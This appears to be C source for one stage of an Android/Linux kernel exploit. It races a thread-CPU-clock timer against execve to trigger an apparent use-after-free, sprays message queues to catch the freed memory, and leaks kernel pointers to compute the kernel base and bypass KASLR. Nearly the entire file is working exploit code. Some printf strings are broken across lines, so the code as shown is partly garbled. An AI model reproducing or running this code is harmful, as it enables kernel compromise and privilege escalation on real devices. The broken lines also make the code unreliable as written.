#define _GNU_SOURCE
#include <errno.h>
#include <pthread.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ipc.h>
#include <sys/msg.h>
#include <sys/wait.h>
#include <sys/socket.h>
#include <sys/xattr.h>
#include <linux/filter.h>
#include <fcntl.h>
#include <time.h>
#include <unistd.h>
#include <sys/syscall.h>
#include "text_offsets.h"

#define NQ      8
#define PL      0x1a0
#define NODE_PL (0x120 - 0x30)
#define ROUNDS  8
#define ROUNDS_OUTER 2
#define P(...) do { char _b[160]; int _n = snprintf(_b, sizeof _b, __VA_ARGS__); if (_n > 0) write(1, _b, _n < (int)sizeof _b ? _n : (int)sizeof _b); } while (0)

static void onsig(int s)
{
	char b[32];
	int n = snprintf(b, sizeof b, "98260: SIG %d\n", s);
	write(1, b, n);
	_exit(9);
}

static void probe(void)
{
	struct sock_filter code[1] = { BPF_STMT(BPF_RET | BPF_K, 0xffff) };
	struct sock_fprog prog = { 1, code };
	char m[32];
	int fd, mq, r;

	errno = 0;
	mq = (int)syscall(__NR_mq_open, "df2q", O_CREAT | O_RDWR, 0600, NULL);
	P("probe mq_open=%d e=%d
", mq, errno);
	if (mq >= 0) {
		memset(m, 0, sizeof m);
		errno = 0;
		r = (int)syscall(__NR_mq_timedsend, mq, m, 32, 1, NULL);
		P("probe mq_send=%d e=%d
", r, errno);
		errno = 0;
		r = (int)syscall(__NR_mq_timedreceive, mq, m, 32, NULL, NULL);
		P("probe mq_recv=%d e=%d
", r, errno);
		syscall(__NR_mq_unlink, "df2q");
	}
	errno = 0; r = setxattr("/data/local/tmp", "user.df2", "A", 1, 0);
	P("probe setxattr=%d e=%d
", r, errno);
	errno = 0; fd = socket(AF_INET, SOCK_DGRAM, 0);
	P("probe socket=%d e=%d
", fd, errno);
	if (fd >= 0) {
		errno = 0;
		r = setsockopt(fd, SOL_SOCKET, SO_ATTACH_FILTER, &prog, sizeof prog);
		P("probe bpf=%d e=%d
", r, errno);
		close(fd);
	}
	errno = 0; r = msgget(IPC_PRIVATE, 0600 | IPC_CREAT);
	P("probe msgget=%d e=%d
", r, errno);
}

struct mb { long t; unsigned char m[PL]; };
static int q[NQ];

static int spray_open(void)
{
	int i;
	for (i = 0; i < NQ; i++) {
		q[i] = msgget(IPC_PRIVATE, 0600 | IPC_CREAT);
		if (q[i] < 0) {
			P("98260: msgget[%d] %s\n", i, strerror(errno));
			return -1;
		}
		if ((i & 7) == 7) P("98260: q=%d\n", i);
	}
	return 0;
}

static void spray_put(unsigned char v)
{
	struct mb b;
	int i;
	b.t = 1;
	memset(b.m, v, PL);
	memcpy(b.m, "DF2UAF", 6);
	for (i = 0; i < NQ; i++)
		msgsnd(q[i], &b, PL, IPC_NOWAIT);
}

static void *thr(void *a)
{
	struct sigevent sev;
	struct itimerspec its;
	timer_t t;
	char *argv[] = { "df2", NULL };
	char *envp[] = { "DF2_UAF=1", NULL };

	(void)a;
	memset(&sev, 0, sizeof sev);
	sev.sigev_notify = SIGEV_NONE;
	memset(&its, 0, sizeof its);
	its.it_value.tv_sec = 3600;

	if (timer_create(CLOCK_THREAD_CPUTIME_ID, &sev, &t) == 0)
		timer_settime(t, 0, &its, NULL);
	execve("/proc/self/exe", argv, envp);
	return NULL;
}

static int one_round(unsigned char v, int *hitq, unsigned char *out)
{
	struct mb b;
	pid_t p;
	int i, r, k, diff;

	p = fork();
	if (p < 0) return -1;
	if (p == 0) {
		pthread_t th;
		if (pthread_create(&th, NULL, thr, NULL) != 0)
			P("98260: pthread_create %s\n", strerror(errno));
		else
			pthread_join(th, NULL);
		_exit(0);
	}

	for (r = 0; r < ROUNDS; r++) {
		spray_put(v);
		usleep(300);
	}

	for (r = 0; r < 100; r++) {
		if (waitpid(p, NULL, WNOHANG) == p) break;
		usleep(10000);
	}
	kill(p, SIGKILL);
	waitpid(p, NULL, 0);

	for (i = 0; i < NQ; i++) {
		memset(&b, 0, sizeof b);
		if (msgrcv(q[i], &b, PL, 0, IPC_NOWAIT) < 0) continue;
		diff = 0;
		for (k = NODE_PL; k < NODE_PL + 24; k++)
			if (b.m[k] != v) { diff = 1; break; }
		if (diff) {
			*hitq = i;
			memcpy(out, b.m, PL);
			return 1;
		}
	}
	return 0;
}

uint64_t uaf_leak_base(void)
{
	unsigned char *out = malloc(PL);
	int hit, i, r, o, rc;
	uint64_t w, cand;

	P("98260: malloc %p\n", (void *)out);
	if (!out) return 0;
	signal(SIGSYS, onsig); signal(SIGSEGV, onsig); signal(SIGBUS, onsig);
	P("98260: uaf v2 enter\n");
	probe();
	rc = spray_open();
	P("98260: spray %s\n", rc ? strerror(errno) : "ready");
	if (rc) return 0;

	for (r = 0; r < ROUNDS_OUTER; r++) {
		hit = -1;
		memset(out, 0, PL);
		P("98260: round %d\n", r);
		o = one_round((unsigned char)(0x41 + r), &hit, out);
		if (o < 0) { P("98260: fork %s\n", strerror(errno)); break; }
		if (!o) { P("98260: r%d no hit\n", r); continue; }

		P("98260: r%d HIT q=%d\n", r, hit);
		for (i = 0; i < PL; i += 8) {
			memcpy(&w, out + i, 8);
			if ((w >> 40) != 0xffffff) continue;
			P("  +0x%03x %016llx\n", i, (unsigned long long)w);
			for (o = 0; text_off[o].n; o++) {
				cand = w - text_off[o].off;
				if ((cand & 0x1fffff) || cand < 0xffffffc000000000ULL ||
				    cand > 0xffffffc0c0000000ULL) continue;
				P("98260: base cand %llx via %s\n",
				  (unsigned long long)cand, text_off[o].n);
				return cand;
			}
		}
	}
	P("98260: leak end\n");
	return 0;
}
